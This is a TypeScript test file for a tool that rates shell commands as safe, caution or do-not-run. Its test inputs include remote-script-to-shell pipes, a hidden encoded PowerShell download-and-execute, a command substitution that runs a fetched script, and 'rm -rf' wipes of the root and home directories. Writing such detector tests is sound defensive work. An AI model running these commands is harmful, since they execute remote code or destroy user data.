import { describe, expect, it } from 'vitest';
import { analyze } from '../src/engine/analyze';
import { encodeUtf16LeBase64 } from '../src/engine/text';

describe('verdicts', () => {
  it('rates everyday installers as safe', () => {
    for (const command of [
      'brew install git',
      'git clone https://example.invalid/project.git',
      'npm i',
      'npm install',
      'pip install requests',
      'winget install Git.Git',
      'apt-get update',
    ]) {
      const result = analyze(command);
      expect(result.verdict, command).toBe('safe');
      expect(result.summary.length).toBeGreaterThan(10);
    }
  });

  it('rates sudo apt as caution, not danger', () => {
    const result = analyze('sudo apt-get install -y git');
    expect(result.verdict).toBe('caution');
    expect(result.findings.some((f) => f.id === 'privilege-escalation')).toBe(true);
    expect(result.findings[0].why.endsWith('.')).toBe(true);
  });

  it('does not treat curl -w as a hidden window', () => {
    const result = analyze('curl -w "%{http_code}" -o /dev/null -s https://example.invalid');
    expect(result.findings.some((f) => f.id === 'hidden-execution')).toBe(false);
    expect(result.verdict).toBe('caution');
  });

  it('rates pipe-to-shell as do not run', () => {
    const result = analyze('curl -fsSL http://example.invalid/a.sh | bash');
    expect(result.verdict).toBe('do-not-run');
    expect(result.summary.toLowerCase()).toContain('downloads');
    expect(result.findings.some((f) => f.id === 'download-and-execute')).toBe(true);
  });

  it('rates a hidden encoded PowerShell command as do not run and shows the layer', () => {
    const payload = 'iwr http://example.invalid/a.ps1 | iex';
    const result = analyze(`powershell -w hidden -enc ${encodeUtf16LeBase64(payload)}`);
    expect(result.verdict).toBe('do-not-run');
    expect(result.layers.some((layer) => layer.technique === 'powershell-encoded')).toBe(true);
    expect(result.decoded).toContain('example.invalid');
  });

  it('rates disk wipes and home wipes as do not run, and node_modules as caution', () => {
    expect(analyze('rm -rf /').verdict).toBe('do-not-run');
    expect(analyze('rm -rf ~').verdict).toBe('do-not-run');
    expect(analyze('rm -rf node_modules').verdict).toBe('caution');
  });

  it('sees a command hidden in a substitution', () => {
    expect(analyze('echo $(curl http://example.invalid/a.sh | bash)').verdict).toBe('do-not-run');
  });

  it('is deterministic and does not throw', () => {
    const command = 'powershell -c "iwr http://example.invalid/a.ps1 | iex"';
    expect(analyze(command)).toEqual(analyze(command));
  });

  it('returns an empty analysis for blank input', () => {
    expect(analyze('   ').empty).toBe(true);
  });
});
